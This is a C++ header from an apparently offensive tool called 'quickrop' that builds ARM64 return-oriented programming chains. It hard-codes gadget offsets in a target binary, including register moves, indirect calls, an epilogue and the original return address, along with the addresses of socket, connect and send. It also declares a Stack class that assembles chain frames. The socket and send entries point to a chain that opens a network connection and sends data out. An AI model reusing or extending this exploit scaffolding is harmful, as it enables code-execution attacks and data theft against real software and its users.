#pragma once

#include <array>
#include <cstddef>
#include <cstdint>
#include <span>
#include <string>
#include <vector>

namespace quickrop::rop {

namespace rva {
inline constexpr uint64_t X8_LOAD = 0x5578644;
inline constexpr uint64_t DATA_GADGET = 0x4b28ef8;
inline constexpr uint64_t PURE_BLR = 0x3d0c38;
inline constexpr uint64_t MOV_W0_2 = 0x50b619c;
inline constexpr uint64_t MOV_X2_X0 = 0x2ffa328;
inline constexpr uint64_t MOV_X1_X0 = 0x1cf61c4;
inline constexpr uint64_t MOV_X1_X20 = 0x5efcc28;
inline constexpr uint64_t ZERO_X0 = 0x28dec8;
inline constexpr uint64_t LOAD_HANDLE = 0x503afdc;
inline constexpr uint64_t CALL_X3X4 = 0x46d3d88;
inline constexpr uint64_t RETURN_FRAME = 0x3261008;
inline constexpr uint64_t EPILOGUE = 0x5ecbc54;
inline constexpr uint64_t ORIGINAL_LR = 0x5ec24b0;
inline constexpr uint64_t WRITER = 0x16aa270;
inline constexpr uint64_t SOCKET = 0x617b120;
inline constexpr uint64_t CONNECT = 0x617b140;
inline constexpr uint64_t SEND = 0x617b200;
}

inline constexpr size_t DATA_ISLAND_SAFE = 0x2f0 - 0x50;
inline constexpr size_t kMaxChainBytes = 128 * 1024 - 8;

class Stack {
public:
    Stack(uint64_t image_base, size_t capacity);

    bool valid() const { return error_.empty(); }
    const std::string& error() const { return error_; }
    uint64_t api(uint64_t address) const { return image_base_ + address; }
    size_t cursor() const { return cursor_; }
    std::span<const uint8_t> bytes() const { return {bytes_.data(), cursor_}; }

    bool q(size_t offset, uint64_t value);
    bool q_here(size_t offset, uint64_t value);
    bool x8(uint64_t api, uint64_t next, uint64_t x20, uint64_t x21, uint64_t x19);
    bool data(std::span<const uint8_t> data, uint64_t next,
              const std::array<uint64_t, 9>& registers);
    bool pure_blr(uint64_t next, uint64_t x20, uint64_t x19);
    bool mov_w0_2(uint64_t next, uint64_t x19);
    bool mov_x2_x0(uint64_t next);
    bool mov_x1_x0(uint64_t next, uint64_t x20, uint64_t x19);
    bool mov_x1_x20(uint64_t next, const std::array<uint64_t, 7>& registers);
    bool zero_x0(uint64_t next);
    bool load_handle(uint64_t next, uint64_t base);
    bool call_x3x4(uint64_t next, uint64_t x19, uint64_t x20);
    bool writer(uint64_t next, uint64_t x20, uint64_t x19, uint64_t x21, uint64_t x29);
    bool return_frame(uint64_t fp);

private:
    bool frame(size_t length);
    bool ensure(size_t end);

    std::vector<uint8_t> bytes_;
    size_t max_bytes_ = 0;
    size_t cursor_ = 0;
    uint64_t image_base_ = 0;
    std::string error_;
};

}
